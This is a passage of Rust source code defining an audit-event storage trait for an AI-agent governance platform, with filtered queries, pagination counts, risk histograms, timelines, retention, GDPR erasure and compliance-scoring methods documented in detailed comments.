use async_trait::async_trait;
use chrono::{DateTime, Utc};
use std::collections::HashMap;
use std::str::FromStr;
use std::sync::{Arc, OnceLock};
use std::time::Duration;

use agentum_core::{
    agent_resolver::AgentResolver, device_resolver::DeviceResolver, models::audit::AuditEvent,
    models::project::ProjectScope, AgentumError, UsageEmitter,
};
use agentum_identity::{
    scope_index::{ScopeAuditQuery, ScopeAuditQueryError},
    tenant_schema::store::PgAgentSchemaStore,
};
use agentum_identity_schema::AgentSchema;
use regex::Regex;
use uuid::Uuid;

/// Filter shape consumed by [`AuditStore::count_governance_events`].
///
/// All fields are borrowed because the scoring module builds many of
/// these per call and they live only for the duration of the await.
/// Lifetimes are simpler than ownership transfer here.
///
/// See the trait method doc for the predicate semantics — this struct
/// is just the data carrier.
#[derive(Debug, Clone)]
pub struct GovernanceCountFilter<'a> {
    pub tenant_id: &'a str,
    /// Narrow to a single agent. `None` = all agents in the tenant.
    pub agent_id: Option<&'a str>,
    pub start_ts: DateTime<Utc>,
    /// `None` = open-ended (effectively "now"); the ClickHouse impl
    /// simply omits the upper-bound clause when this is `None`.
    pub end_ts: Option<DateTime<Utc>>,
    /// Empty slice → no `event_type` predicate. Multiple entries →
    /// `event_type IN (...)`.
    pub event_types: &'a [&'a str],
    /// Add `AND policy_hash != ''` to the predicate. Used by the
    /// Policy Enforcement coverage check.
    pub require_policy_hash: bool,
    /// Add `AND risk_score > <x>` (or OR — see `event_type_or_risk`).
    pub min_risk_score: Option<f64>,
    /// When `true` AND both `event_types` and `min_risk_score` are
    /// populated, the predicate becomes
    /// `(event_type IN (...) OR risk_score > x)` rather than AND.
    /// Used by the high-risk-agent count.
    pub event_type_or_risk: bool,
    /// `COUNT(DISTINCT agent_id)` instead of `COUNT(*)`.
    pub distinct_agents: bool,
    /// Restrict the agent_id set to this list — used by the audit-trail
    /// coverage check to count ONLY registered active agents (not every
    /// agent_id that ever appeared in audit, which includes test
    /// fixtures and ghost IDs from deleted agents). Empty slice → no
    /// restriction (count all agents matching the other filters).
    ///
    /// Wire form in the SQL is `agent_id IN ('a','b',...)`. Empty list
    /// means the filter is omitted entirely so we don't issue a
    /// degenerate `agent_id IN ()`.
    pub restrict_to_agent_ids: &'a [&'a str],
}

/// Per-(agent, user) activity rollup returned by
/// [`AuditStore::count_user_activity`].
///
/// Both counts are derived from the ClickHouse `audit_events` table — the
/// authoritative source — for a single windowed scan grouped by
/// `(agent_id, agent_user_id)`. The materializer uses these to populate
/// `user_activity_snapshots.request_count` / `tool_call_count` and the
/// `agent_users` aggregates, replacing the previously-hardcoded zeros.
#[derive(Debug, Clone)]
pub struct UserActivityCount {
    pub agent_id: String,
    pub agent_user_id: String,
    /// Count of `llm_call` events in the window.
    pub request_count: u64,
    /// Count of `llm_tool_call_{allowed,blocked,observed}` events in the window.
    pub tool_call_count: u64,
}

/// Time-bucketed audit aggregation row returned by
/// [`AuditStore::query_timeline`].
///
/// **Why this exists.** The workspace/tenant timeline charts previously ran a
/// `date_trunc(...) GROUP BY` directly against the Postgres pool. But
/// production audit data lives in ClickHouse — the Postgres `audit_events`
/// table is empty — so every timeline bucket computed as zero. This row is the
/// store-agnostic shape; the ClickHouse impl dispatches `toStartOfMinute /
/// toStartOfHour / toStartOfDay(ts)` by bucket name in place of `date_trunc`,
/// and the Postgres impl keeps the original SQL for tests/dev.
///
/// `bucket` is the truncated timestamp rendered as text (`YYYY-MM-DD
/// HH:MM:SS`) so the existing frontend `ts` field shape is unchanged.
#[derive(Debug, Clone)]
pub struct TimelineBucket {
    pub bucket: String,
    pub events: i64,
    pub avg_risk: f64,
    pub denies: i64,
    pub data_redacted: i64,
}

/// Time-bucket granularity for [`AuditStore::query_timeline`]. The API layer
/// whitelist-validates the operator's `?bucket=` param down to one of these
/// before it reaches the store, so the store never sees an arbitrary string
/// (no SQL-injection surface in the bucket dispatch).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum TimelineBucketWidth {
    Hour,
    Day,
    Week,
}

impl TimelineBucketWidth {
    /// Map a whitelisted bucket label to the granularity. Anything other than
    /// `"day"` / `"week"` falls back to `Hour` — mirrors the existing
    /// handler-side `match q.bucket { "day" => …, "week" => …, _ => "hour" }`.
    pub fn from_label(label: &str) -> Self {
        match label {
            "day" => Self::Day,
            "week" => Self::Week,
            _ => Self::Hour,
        }
    }

    /// Postgres `date_trunc` unit literal.
    fn pg_unit(self) -> &'static str {
        match self {
            Self::Hour => "hour",
            Self::Day => "day",
            Self::Week => "week",
        }
    }
}

/// A single audit event projected for the session replay / cost endpoints,
/// returned by [`AuditStore::query_session_events`]. Mirrors the Postgres row
/// shape the `sessions.rs` handler used to deserialize directly so the
/// response DTO is byte-for-byte unchanged.
#[derive(Debug, Clone)]
pub struct SessionAuditEvent {
    pub event_id: String,
    pub event_type: String,
    pub ts: String,
    pub agent_id: String,
    pub session_id: String,
    pub actor: String,
    pub tool: String,
    pub resource: String,
    pub outcome: String,
    pub rule_id: String,
    pub risk_score: f64,
    pub detail: String,
}

/// Pluggable persistence backend for audit events.
// reason: query/count are the trait surface — each parameter maps to an audit
// query filter column. Bundling into a struct would force every store impl and
// every caller to thread an extra type through the API for no behaviour change.
#[allow(clippy::too_many_arguments)]
#[async_trait]
pub trait AuditStore: Send + Sync {
    async fn write_batch(&self, events: &[AuditEvent]) -> Result<(), AgentumError>;
    // `include_inbound_super_admin` (the 11th arg): when `true` and a
    // `tenant_id` filter is supplied, widen the `WHERE` clause to
    // `(tenant_id = ? OR target_tenant_id = ?)` so a non-SuperAdmin operator
    // querying their own tenant's audit feed also sees cross-tenant
    // SuperAdmin actions that targeted them. Every caller picks a value
    // explicitly:
    //   * operator audit feed / compliance / DSAR / breach response →
    //     `true` (the visibility-gap closure point).
    //   * analytics / telemetry / read-only counters → `false`
    //     (avoid double-counting cross-tenant events as same-tenant
    //     activity).
    // Has no effect when `tenant_id` is `None` (admin / cross-tenant
    // scans already see everything).
    async fn query(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        // Multi-value `event_types` filter (`?event_types=`). A
        // non-empty slice interpolates `AND event_type IN ('a','b',…)`. Each
        // entry is validated against `VALID_EVENT_TYPES` (same whitelist the
        // single `event_type` param above uses) before interpolation. Empty
        // slice → no predicate. Composes (AND) with the single `event_type`
        // filter when both are set. Landing surface for the Agent-detail
        // Audit tab's agent-modification preset.
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        // Single-value `tool` filter (`?tool=`). `Some` with a
        // `%` interpolates `tool LIKE '<safe>'`; `Some` without becomes
        // `tool = '<safe>'`. `None` adds no predicate. Operator-supplied,
        // so it is routed through `ch_string_safe` in the ClickHouse impl.
        tool: Option<&str>,
        // Multi-pattern `tool` filter (OR-of-LIKEs). A non-empty
        // slice interpolates `(tool LIKE 'p1' OR tool LIKE 'p2' …)`. Empty
        // slice → no predicate. Landing surface for the
        // `/tenant/audit/changes` preset.
        tool_patterns: &[String],
        // Opt-in workspace/project narrowing pushed into the
        // SQL `WHERE` clause so paginated `total` reflects the filtered
        // set. Replaces the client-side `Warning: 299` shim.
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        // V01a — per-dimension equality filters pushed into the
        // SQL `WHERE` clause. Each entry generates `AND dim_<key> = ?`
        // (ClickHouse) or `AND TRUE` (Postgres fallback — dim columns
        // are ClickHouse-only). Keys are validated against the same
        // `^[a-z][a-z0-9_]{0,31}$` regex `agentum-identity-schema` uses
        // for dimension names; values are routed through `ch_string_safe`
        // before bind. Capped at [`MAX_DIM_FILTERS`] per request to
        // bound SQL build size. Empty map → no predicate added.
        dim: &HashMap<String, String>,
        limit: u32,
        offset: i64,
        include_inbound_super_admin: bool,
        // LOG-R1c — server-side facet filters. `decision_source` narrows to one
        // ADR-0010 plane id; `turn_id` narrows to one governed turn. Routed
        // through `ch_string_safe` (ClickHouse) / bound positionally (Postgres).
        // `None` adds no predicate.
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        // SUC-UI-1a — identity/session pivot filters. Each narrows the feed to
        // one canonical value (`AND col = ?` when `Some`; `None` adds no
        // predicate; all additive + backward-compatible). Routed through the
        // same `ch_string_safe` guard the string filters above use on the
        // ClickHouse path. `session_id` / `agent_user_id` are real columns on
        // the Postgres/SQLite fallback (persisted at write); `mcp_server_id` /
        // `user_tier` are ClickHouse-only, so the Postgres path accepts them
        // for signature parity but adds no predicate (mirrors `turn_id`).
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
    ) -> Result<Vec<AuditEvent>, AgentumError>;

    /// Bin every event's `risk_score` into one of ten deciles
    /// (0–10%, 10–20%, …, 90–100%) and return the count per bin.
    ///
    /// **Why this exists.** The dashboard's "Risk Distribution" histogram
    /// used to materialise the raw row set via `query()` with a 10 000-row
    /// cap and bin client-side. On any tenant past that threshold the
    /// "EVENTS SCORED" headline silently truncated to 10 000. This method
    /// pushes the binning into the store so the histogram reflects the
    /// real total — ClickHouse does the `GROUP BY` cheaply, no row cap.
    ///
    /// Result is always a 10-element `Vec<u64>` where `bins[i]` is the
    /// count of events whose `risk_score ∈ [i*0.1, (i+1)*0.1)` (closed
    /// at the top: `bins[9]` includes `1.0`).
    ///
    /// Default impl returns ten zeros so backends without an audit table
    /// (test in-memory store, Postgres dev pool) degrade gracefully —
    /// the dashboard renders an empty histogram rather than a 500.
    async fn risk_score_histogram(
        &self,
        _tenant_id: Option<&str>,
        _agent_id: Option<&str>,
        _from: Option<DateTime<Utc>>,
        _to: Option<DateTime<Utc>>,
    ) -> Result<[u64; 10], AgentumError> {
        Ok([0u64; 10])
    }

    /// Count matching audit events (for pagination `total` field).
    /// Applies the same filters as `query` but returns a count instead of rows.
    async fn count(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        // Same multi-value `event_types` filter as `query` so a
        // paginated `total` reflects the same `event_type IN (...)` narrowing.
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        // Same `tool` / `tool_patterns` filters as `query` so a
        // paginated `total` reflects the same narrowing.
        tool: Option<&str>,
        tool_patterns: &[String],
        // Same opt-in scope params as `query`. Must be threaded
        // through so the handler's `tokio::join!(count, query)` returns
        // filter-consistent values; otherwise paginated `total` over-
        // reports against the narrowed page.
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        // V01a — see `query` doc. Must be threaded through so
        // paginated `total` reflects the same dim narrowing.
        dim: &HashMap<String, String>,
        // Operator's `allowed_project_ids_for_audit`
        // set, threaded into the count so `total` matches the post-filtered
        // events count. Empty slice → no `project_id IN (...)` predicate
        // (caller has tenant-wide access, mirrors `allowed_projects = None`
        // in `apply_scope_filter`). Non-empty slice → AND `project_id IN
        // ('a','b',...)`. Values are validated as UUID-shape before
        // interpolation. Without this, a project-scoped operator could
        // observe a `total` larger than the visible `events.length` for
        // workspace-aggregate audit queries — a count-only leak that lets
        // them infer the existence of rows in sibling projects.
        allowed_projects: &[String],
        // LOG-R1c — same server-side facet filters as `query`. Must be
        // threaded through so paginated `total` reflects the same
        // `decision_source` / `turn_id` narrowing.
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        // SUC-UI-1a — same identity/session pivot filters as `query`. Must be
        // threaded through so paginated `total` reflects the same
        // `agent_user_id` / `session_id` / `mcp_server_id` / `user_tier`
        // narrowing.
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
    ) -> Result<u64, AgentumError>;

    /// U2 (AUD-1 / AUD-2) — [`AuditStore::query`] plus the operator-feed
    /// refinements in [`AuditFeedRefine`] (hide "Test a command" dry runs;
    /// bounded free-text search). The SQL stores push both predicates into
    /// the `WHERE` clause so pagination and `total` stay honest.
    ///
    /// Default impl (stub / in-memory stores only): runs `query` and applies
    /// the refinements in memory. Pagination is approximate there; the
    /// ClickHouse and Postgres stores override this.
    async fn query_refined(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        limit: u32,
        offset: i64,
        include_inbound_super_admin: bool,
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
        refine: &AuditFeedRefine,
    ) -> Result<Vec<AuditEvent>, AgentumError> {
        refine.validate()?;
        if refine.is_noop() {
            return self
                .query(
                    tenant_id,
                    agent_id,
                    event_type,
                    event_types,
                    from,
                    to,
                    user_email,
                    user_trust,
                    resource_id,
                    tool,
                    tool_patterns,
                    workspace_id,
                    project_id,
                    dim,
                    limit,
                    offset,
                    include_inbound_super_admin,
                    decision_source,
                    turn_id,
                    agent_user_id,
                    session_id,
                    mcp_server_id,
                    user_tier,
                )
                .await;
        }
        let rows = self
            .query(
                tenant_id,
                agent_id,
                event_type,
                event_types,
                from,
                to,
                user_email,
                user_trust,
                resource_id,
                tool,
                tool_patterns,
                workspace_id,
                project_id,
                dim,
                limit,
                offset,
                include_inbound_super_admin,
                decision_source,
                turn_id,
                agent_user_id,
                session_id,
                mcp_server_id,
                user_tier,
            )
            .await?;
        Ok(rows.into_iter().filter(|e| refine.matches(e)).collect())
    }

    /// U2 — [`AuditStore::count`] with the same [`AuditFeedRefine`]
    /// narrowing as [`AuditStore::query_refined`], so `total` matches.
    ///
    /// Default impl (stub / in-memory stores only) counts a bounded
    /// in-memory filtered scan; the SQL stores override it.
    async fn count_refined(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        allowed_projects: &[String],
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
        refine: &AuditFeedRefine,
    ) -> Result<u64, AgentumError> {
        refine.validate()?;
        if refine.is_noop() {
            return self
                .count(
                    tenant_id,
                    agent_id,
                    event_type,
                    event_types,
                    from,
                    to,
                    user_email,
                    user_trust,
                    resource_id,
                    tool,
                    tool_patterns,
                    workspace_id,
                    project_id,
                    dim,
                    allowed_projects,
                    decision_source,
                    turn_id,
                    agent_user_id,
                    session_id,
                    mcp_server_id,
                    user_tier,
                )
                .await;
        }
        let rows = self
            .query(
                tenant_id,
                agent_id,
                event_type,
                event_types,
                from,
                to,
                user_email,
                user_trust,
                resource_id,
                tool,
                tool_patterns,
                workspace_id,
                project_id,
                dim,
                DEFAULT_REFINE_SCAN_CAP,
                0,
                false,
                decision_source,
                turn_id,
                agent_user_id,
                session_id,
                mcp_server_id,
                user_tier,
            )
            .await?;
        // Fail closed on the operator's project allowlist: a non-empty
        // slice keeps only rows whose `project_id` is in it.
        Ok(rows
            .iter()
            .filter(|e| refine.matches(e))
            .filter(|e| {
                allowed_projects.is_empty()
                    || e.project_id
                        .as_deref()
                        .is_some_and(|p| allowed_projects.iter().any(|a| a == p))
            })
            .count() as u64)
    }

    /// Time-bucketed audit aggregation for the timeline charts.
    ///
    /// **Why this exists.** The workspace + tenant timeline handlers used to
    /// run a `date_trunc(...) GROUP BY` directly against the Postgres pool, but
    /// production audit data lives in ClickHouse (the Postgres `audit_events`
    /// table is empty), so the charts rendered all-zero in prod. Routing through
    /// the store lets the ClickHouse impl dispatch `toStartOfHour/Day(ts)` while
    /// the Postgres impl keeps the original `date_trunc` SQL for tests/dev.
    ///
    /// `tenant_id` is required (every caller is tenant-scoped). `agent_id`
    /// narrows to a single agent when `Some`. `allowed_projects`, when
    /// non-empty, restricts to `project_id IN (...)`; an empty slice means no
    /// project predicate (tenant- or workspace-wide access). Buckets are
    /// returned ordered ascending, capped at 720 rows (matching the legacy
    /// `LIMIT 720`).
    ///
    /// Default impl returns an empty vec so backends without an audit table
    /// degrade gracefully (empty chart, not a 500).
    async fn query_timeline(
        &self,
        _tenant_id: &str,
        _agent_id: Option<&str>,
        _from: DateTime<Utc>,
        _to: DateTime<Utc>,
        _bucket: TimelineBucketWidth,
        _allowed_projects: &[String],
    ) -> Result<Vec<TimelineBucket>, AgentumError> {
        Ok(Vec::new())
    }

    /// R99 — time-bucketed aggregate over EXACTLY the rows the project audit
    /// list counts (`count_refined` with the same [`AuditRefinedFilter`]),
    /// further narrowed by the console [`AuditTimelineFacets`]. Backs the
    /// project audit pressure map so it no longer undercounts a filtered
    /// list. Ascending buckets, capped at 720.
    ///
    /// Default impl (stub / in-memory / Postgres dev stores): a bounded
    /// in-memory scan through `query_refined`, so it is approximate past
    /// `DEFAULT_REFINE_SCAN_CAP` rows. The ClickHouse store overrides it
    /// with a single `GROUP BY` and never fetches rows.
    async fn query_timeline_refined(
        &self,
        filter: &AuditRefinedFilter<'_>,
        facets: &AuditTimelineFacets<'_>,
        bucket: TimelineBucketWidth,
    ) -> Result<Vec<RefinedTimelineBucket>, AgentumError> {
        let empty_dim = HashMap::new();
        let default_refine = AuditFeedRefine::default();
        let rows = self
            .query_refined(
                filter.tenant_id,
                filter.agent_id,
                filter.event_type,
                filter.event_types,
                filter.from,
                filter.to,
                filter.user_email,
                filter.user_trust,
                filter.resource_id,
                filter.tool,
                filter.tool_patterns,
                filter.workspace_id,
                filter.project_id,
                filter.dim.unwrap_or(&empty_dim),
                DEFAULT_REFINE_SCAN_CAP,
                0,
                false,
                filter.decision_source,
                filter.turn_id,
                filter.agent_user_id,
                filter.session_id,
                filter.mcp_server_id,
                filter.user_tier,
                filter.refine.unwrap_or(&default_refine),
            )
            .await?;
        let allowed = filter.allowed_projects;
        Ok(fold_refined_timeline(
            rows.iter().filter(|e| facets.matches(e)).filter(|e| {
                allowed.is_empty()
                    || e.project_id
                        .as_deref()
                        .is_some_and(|p| allowed.iter().any(|a| a == p))
            }),
            bucket,
        ))
    }

    /// Cursor-paginated audit event list for a single session, ordered
    /// `ts ASC, event_id ASC`. Used by the session replay endpoint. When
    /// `after` is `Some`, only events whose `event_id` sorts strictly after
    /// the cursor are returned (matching the legacy keyset pagination). The
    /// caller passes `limit + 1` to detect a next page; this method returns
    /// up to `limit` rows.
    ///
    /// **Why this exists.** Same root cause as `query_timeline` — the session
    /// replay handler queried the empty Postgres `audit_events` table directly,
    /// so prod session timelines were always empty.
    ///
    /// Default impl returns an empty vec for backends without an audit table.
    async fn query_session_events(
        &self,
        _session_id: &str,
        _after: Option<&str>,
        _limit: i64,
    ) -> Result<Vec<SessionAuditEvent>, AgentumError> {
        Ok(Vec::new())
    }

    /// Return the raw `detail` JSON blobs for the `llm_call` / `usage` events
    /// of a single session, used by the session-cost aggregation handler to
    /// price each call. The handler owns the per-model pricing math; the store
    /// just supplies the matching detail strings.
    ///
    /// **Why this exists.** The session-cost handler queried the empty Postgres
    /// `audit_events` table directly (`event_type = 'llm_call' AND outcome =
    /// 'usage'`), so every session reported `$0` cost in prod.
    ///
    /// Default impl returns an empty vec for backends without an audit table.
    ///
    /// `tenant_id` scopes the read: `Some(t)` only counts events stamped with
    /// tenant `t`, so another tenant's events that reuse the session id never
    /// leak into (or inflate) the cost. `None` is reserved for platform-wide
    /// readers.
    async fn query_session_cost_details(
        &self,
        _session_id: &str,
        _tenant_id: Option<&str>,
    ) -> Result<Vec<String>, AgentumError> {
        Ok(Vec::new())
    }

    /// Delete audit events older than `days` days.
    /// Returns the number of rows deleted.
    /// Default implementation is a no-op (e.g., ClickHouse manages its own retention via TTL).
    ///
    /// `workspace_id` / `project_id` are optional
    /// scope narrowers wired through from the project-scoped
    /// `POST /workspaces/{ws}/projects/{p}/audit/prune` route. When `Some(_)`
    /// the DELETE is additionally restricted to events matching that scope;
    /// `None` preserves the legacy tenant-wide prune semantics for tests and
    /// any callers without a scope context.
    async fn prune_older_than(
        &self,
        _days: u32,
        _workspace_id: Option<&str>,
        _project_id: Option<&str>,
    ) -> Result<u64, AgentumError> {
        Ok(0)
    }

    /// Delete all events for the given tenant with
    /// `ts < older_than`. Used by the tiered retention engine after a
    /// successful cold-tier export. Default is a no-op so implementations
    /// that manage retention internally (ClickHouse TTL) can ignore the
    /// signal; the CH impl overrides with a real lightweight DELETE.
    async fn delete_tenant_events_older_than(
        &self,
        _tenant_id: &str,
        _older_than: DateTime<Utc>,
    ) -> Result<(), AgentumError> {
        Ok(())
    }

    /// Count of events currently in the hot tier for a
    /// tenant. Exposed for the `GET /retention/status` dashboard.
    async fn tenant_event_count(&self, _tenant_id: &str) -> Result<u64, AgentumError> {
        Ok(0)
    }

    /// Governance-scoring count.
    ///
    /// **Why this exists**: the compliance
    /// scoring module previously queried `FROM audit_events` directly
    /// against the **Postgres** pool. But production audit data lives
    /// in ClickHouse — the Postgres table is at best a thin shadow
    /// (a handful of rows from migrations / tests). The result was
    /// every audit-derived score (Policy Enforcement, Revocation
    /// Drills, Human Oversight, etc.) computing as 0 on a real
    /// deployment because the rows were in the other database.
    ///
    /// This method abstracts the audit query through the trait so
    /// callers don't pick the wrong backend. The filter is shaped
    /// after the actual query patterns in `compliance_scoring.rs`:
    ///
    ///   - `event_types` empty → match any type; populated → `IN (...)`
    ///   - `require_policy_hash = true` → AND `policy_hash != ''`
    ///   - `min_risk_score = Some(x)` → AND `risk_score > x` …
    ///     UNLESS `event_type_or_risk = true`, in which case the
    ///     predicate becomes `(event_type IN (...) OR risk_score > x)`
    ///     (used by the high-risk-agent count which fires on either
    ///     a deny OR an elevated risk score)
    ///   - `distinct_agents = true` → `COUNT(DISTINCT agent_id)`
    ///     instead of `COUNT(*)`
    ///   - `end_ts` `None` → use "now" implicitly via no upper bound
    ///
    /// Default impl returns 0 — backends without an audit_events table
    /// (Postgres test backend) skip the count gracefully rather than
    /// failing. Real backends override; see `ClickHouseAuditStore`.
    async fn count_governance_events(
        &self,
        _filter: &GovernanceCountFilter<'_>,
    ) -> Result<u64, AgentumError> {
        Ok(0)
    }

    /// Rewrite the caller-supplied set of identifying
    /// columns on every event in `event_ids` to the literal value
    /// `[ERASED]`. Backs GDPR Article 17 right-to-erasure for **user
    /// subjects** (where the identifying columns — user_email, user_id,
    /// actor, resource_id — are all non-key and can be mutated in place).
    ///
    /// For **agent subjects** the identifier (`agent_id`) is part of the
    /// ClickHouse `ORDER BY` sort key and cannot be mutated via ALTER
    /// UPDATE; those rows must be removed entirely via
    /// [`delete_events_by_id`]. The engine picks the right primitive
    /// based on subject type; this method is the UPDATE path only.
    ///
    /// Implementations must be idempotent (rewriting an already-
    /// `[ERASED]` cell is a no-op, so retry is safe after a crash
    /// between UPDATE and log finalisation).
    ///
    /// Returns the number of rows affected by the UPDATE. Callers use
    /// this only for telemetry; the erasure_log row is finalised
    /// independently.
    ///
    /// `columns` is the explicit whitelist of columns to rewrite; see
    /// [`crate::erasure::columns_for`] for the canonical selection per
    /// subject type.
    async fn erase_events_by_id(
        &self,
        _tenant_id: &str,
        _event_ids: &[String],
        _columns: &[&str],
    ) -> Result<u64, AgentumError> {
        Err(AgentumError::AuditQuery(
            "erase_events_by_id not implemented for this audit store".into(),
        ))
    }

    /// Delete rows entirely for the given `event_ids`.
    /// Used by the erasure sweeper for **agent subjects**, whose
    /// identifying column (`agent_id`) is part of the ClickHouse
    /// `ORDER BY` sort key and therefore cannot be modified by
    /// `ALTER TABLE ... UPDATE` (CH error code 420,
    /// `CANNOT_UPDATE_COLUMN`). Full row removal is the GDPR-consistent
    /// alternative: the rows are no longer findable by the agent_id
    /// handle, which is the whole point of the erasure for an agent
    /// subject (where the agent_id _is_ the PII handle). User-subject
    /// erasure uses [`erase_events_by_id`] instead, which mutates only
    /// the non-key identity columns.
    ///
    /// Must be idempotent — re-deleting an already-gone row is a
    /// no-op. Returns the number of rows affected.
    async fn delete_events_by_id(
        &self,
        _tenant_id: &str,
        _event_ids: &[String],
    ) -> Result<u64, AgentumError> {
        Err(AgentumError::AuditQuery(
            "delete_events_by_id not implemented for this audit store".into(),
        ))
    }

    /// Look up a single event by its `event_id` for a given tenant.
    /// Returns `Ok(None)` when the event does not exist (or belongs to
    /// another tenant — implementations MUST scope by tenant_id to
    /// prevent cross-tenant disclosure via the snapshot endpoint).
    ///
    /// Used by the incident-snapshot endpoint to resolve an anchor event
    /// to its `(ts, tenant_id)` so the surrounding window can be computed.
    /// Default implementation returns `Ok(None)`; production backends
    /// override with a `WHERE event_id = $1 AND tenant_id = $2` query.
    async fn get_event_by_id(
        &self,
        _tenant_id: &str,
        _event_id: &str,
    ) -> Result<Option<AuditEvent>, AgentumError> {
        Ok(None)
    }

    /// Return all events for `tenant_id` where any of
    /// `user_email`, `user_id`, or `actor` matches one of the values in
    /// `candidates`.  Used by the DSAR exporter: the caller passes both the
    /// subject's plaintext value (in case the tenant's policy is Plaintext)
    /// and its HMAC form (`hmac-sha256:<16-hex>`, in case the policy is the
    /// standard Hmac).  `limit` caps rows returned (most recent first).
    ///
    /// Default implementation falls back to repeated `query` calls filtered
    /// by `user_email` only — correct but misses `user_id` / `actor` matches;
    /// real stores should override for OR-matching in a single round-trip.
    /// Borrow this store's underlying `clickhouse::Client` if the
    /// implementation has one. Returns `None` by default so non-ClickHouse
    /// fakes (e.g. [`DbAuditStore`]) don't need to change. Callers that
    /// require ClickHouse (e.g. behavioral metrics, which run analytical
    /// queries against `audit_events` directly) should surface a 500-class
    /// error when this is `None` rather than silently returning empty data.
    ///
    /// Sync method (returns a borrow tied to `&self`); no `async` keyword.
    fn clickhouse_client(&self) -> Option<&clickhouse::Client> {
        None
    }

    /// Count audit-chain-break events in
    /// `[from, to]` scoped to `(tenant_id, workspace_id)`, returning both
    /// the workspace-wide total AND a `project_id → count` map.
    ///
    /// The Posture dashboard exposes a workspace-level `audit_anomalies_24h`
    /// counter (the stat band) AND a per-project `has_audit_anomaly` flag.
    /// Both are populated by this single ClickHouse round-trip; the handler
    /// turns the map into the boolean via `count > 0`.
    ///
    /// **v1 definition.** "Chain break" means an audit event with
    /// `event_type = 'audit_chain_break'`. As of HEAD no production code
    /// path emits such rows — the integrity verifier is the future
    /// producer. Until that ships,
    /// the count is always 0 in deployments, which matches the design's
    /// stance ("chain breaks only in v1 — deterministic, behavioral lights
    /// up later"). The query is correct now and starts returning real
    /// counts the moment the verifier begins writing.
    ///
    /// **Default impl** returns `(0, empty map)` so non-ClickHouse backends
    /// (test fakes, the legacy Postgres `DbAuditStore`) compose gracefully
    /// with the handler — the dashboard renders zeros, not a 500.
    async fn count_chain_breaks_in_window(
        &self,
        _tenant_id: &str,
        _workspace_id: &str,
        _from: DateTime<Utc>,
        _to: DateTime<Utc>,
    ) -> Result<(u64, std::collections::HashMap<String, u64>), AgentumError> {
        Ok((0, std::collections::HashMap::new()))
    }

    /// Roll up per-(agent, user) activity counts from `audit_events` for a
    /// tenant over `[since, now]`. Used by the U01a user-activity
    /// materializer to source `request_count` / `tool_call_count` from
    /// ClickHouse (the authoritative store) instead of Postgres `sessions`.
    ///
    /// Only rows with a non-empty `agent_user_id` are grouped — events with
    /// no resolved user dimension are excluded (they cannot be attributed to
    /// a `user_activity_snapshots` row). A single windowed GROUP BY keeps the
    /// background pass bounded — no per-user round-trip.
    ///
    /// **Default impl** returns an empty vec so non-ClickHouse backends (test
    /// fakes, the legacy Postgres `DbAuditStore`) compose gracefully — the
    /// materializer just writes zeros, matching pre-R32 behaviour.
    async fn count_user_activity(
        &self,
        _tenant_id: &str,
        _since: DateTime<Utc>,
    ) -> Result<Vec<UserActivityCount>, AgentumError> {
        Ok(Vec::new())
    }

    /// Distinct values of a `dim_<key>` column with first/last seen + count,
    /// read directly from the audit plane. Powers the Customers-view fallback
    /// for declared customer dimensions the single-`scoping_dimension`
    /// populator never materialises (LOG-R3d). Default = empty (non-ClickHouse
    /// backends / test stubs render no fallback rows).
    async fn distinct_dim_values(
        &self,
        _tenant_id: &str,
        _dim_column: &str, // already-validated `dim_<key>`
        _search: Option<&str>,
        _limit: u32,
    ) -> Result<Vec<DistinctDimValue>, AgentumError> {
        Ok(Vec::new())
    }

    /// EV-BE workspace-posture (Task 2.2) — per-device deny-rate for the
    /// trailing 24h, scoped to `(tenant_id, workspace_id)`.
    ///
    /// Returns a map of `device_id (string) -> deny_rate_24h` computed
    /// over the last 24h of `decision_emitted` events in
    /// `endpoint_audit_events`. `deny_rate = count(decision == 'deny') /
    /// count(decision_emitted events)` per device. A device with zero
    /// events in the window is absent from the map — callers default to
    /// `0.0`.
    ///
    /// **Default impl** returns an empty map so non-ClickHouse backends
    /// (test fakes, the legacy Postgres `DbAuditStore`) compose with the
    /// workspace-posture handler: every device just sees `deny_rate_24h
    /// = 0.0` rather than a 500.
    async fn query_device_deny_rates_24h(
        &self,
        _tenant_id: &str,
        _workspace_id: &str,
    ) -> Result<std::collections::HashMap<String, f32>, AgentumError> {
        Ok(std::collections::HashMap::new())
    }

    /// SUC-UI-4a — per-customer deny-rate over a recent window (hours),
    /// scoped to `(tenant_id, agent_id)` and grouped by whichever customer
    /// dimension column the tenant materialised (`dim_customer_id` /
